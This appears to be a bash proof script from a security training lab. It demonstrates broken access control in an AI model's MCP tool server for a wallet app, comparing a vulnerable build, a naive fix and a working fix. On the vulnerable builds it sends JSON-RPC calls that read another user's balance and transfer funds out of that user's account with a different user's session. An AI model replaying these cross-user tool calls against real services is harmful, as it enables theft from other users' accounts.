#!/usr/bin/env bash
# Station 14 proof — the assistant's tool surface.
# Every line printed here is a request the lab answered.
set -u

# Same harness as the other proof scripts: start a lab on a throwaway database
# unless BASE is given, so the transcript is reproducible with one command.
PORT=${PORT:-3230}
BASE=${BASE:-}
DIR="$(cd "$(dirname "$0")/.." && pwd)"
JAR=$(mktemp)
DATA="$(mktemp -d)"
PID=""
cleanup() { [ -n "$PID" ] && kill "$PID" 2>/dev/null && wait "$PID" 2>/dev/null; rm -rf "$JAR" "$DATA"; }
trap cleanup EXIT

if [ -z "$BASE" ]; then
  BASE="http://localhost:$PORT"
  cd "$DIR"
  PORT="$PORT" DATA_DIR="$DATA" node server.js >/dev/null 2>&1 &
  PID=$!
  for _ in $(seq 1 100); do curl -sf "$BASE/api/health" >/dev/null 2>&1 && break; sleep 0.1; done
fi

login() {
  curl -s -c "$JAR" -o /dev/null -X POST "$BASE/login" \
    --data-urlencode "email=$1" --data-urlencode "password=$2"
}

rpc() { # build, body
  curl -s -b "$JAR" -X POST "$BASE/mcp" \
    -H 'content-type: application/json' -H "x-lab-build: $1" -d "$2" | jq -c .
}

echo "== who is the session, and what does the app think =="
login bob@globex.test bob123
echo "\$ POST /login  (bob@globex.test)"
echo

echo "== tools/list, vulnerable build =="
echo "\$ POST /mcp {\"method\":\"tools/list\"} -H 'x-lab-build: vuln'"
rpc vuln '{"jsonrpc":"2.0","id":1,"method":"tools/list"}'
echo

echo "== control: bob asks for bob =="
echo "\$ POST /mcp tools/call wallet_balance {user_id: 2}   (bob's cookie)"
rpc vuln '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"user_id":2}}}'
echo

echo "== attack: bob asks for alice, same cookie =="
echo "\$ POST /mcp tools/call wallet_balance {user_id: 1}   (bob's cookie)"
rpc vuln '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"user_id":1}}}'
echo

echo "== the same attack, and money moves =="
echo "\$ POST /mcp tools/call wallet_transfer {from_user_id: 1, to_user_id: 2, amount: 50000}"
rpc vuln '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"wallet_transfer","arguments":{"from_user_id":1,"to_user_id":2,"amount":50000}}}'
echo "\$ POST /mcp tools/call wallet_balance {user_id: 1}   (alice, after)"
rpc vuln '{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"user_id":1}}}'
echo "\$ POST /mcp tools/call wallet_balance {user_id: 2}   (bob, after)"
rpc vuln '{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"user_id":2}}}'
echo

echo "== the fix that fails: the parameter is gone from the schema =="
echo "\$ POST /mcp {\"method\":\"tools/list\"} -H 'x-lab-build: naive'"
rpc naive '{"jsonrpc":"2.0","id":7,"method":"tools/list"}'
echo "\$ the same attack against that build"
rpc naive '{"jsonrpc":"2.0","id":8,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"user_id":1}}}'
echo "\$ and the other tool, which the patch never touched"
rpc naive '{"jsonrpc":"2.0","id":81,"method":"tools/call","params":{"name":"wallet_transfer","arguments":{"from_user_id":1,"to_user_id":2,"amount":25000}}}'
echo

echo "== the fix that holds =="
echo "\$ POST /mcp tools/call wallet_balance {user_id: 1} -H 'x-lab-build: fixed'"
rpc fixed '{"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"user_id":1}}}'
echo "\$ the same request plus one harmless argument"
rpc fixed '{"jsonrpc":"2.0","id":10,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"user_id":1,"currency":"EGP"}}}'
echo "\$ the same transfer, against the build that holds"
rpc fixed '{"jsonrpc":"2.0","id":82,"method":"tools/call","params":{"name":"wallet_transfer","arguments":{"from_user_id":1,"to_user_id":2,"amount":25000}}}'
echo "\$ the call the tool is actually for"
rpc fixed '{"jsonrpc":"2.0","id":11,"method":"tools/call","params":{"name":"wallet_balance","arguments":{"currency":"EGP"}}}'
echo

echo "== what the server recorded =="
curl -s -b "$JAR" "$BASE/api/mcp/calls"
echo
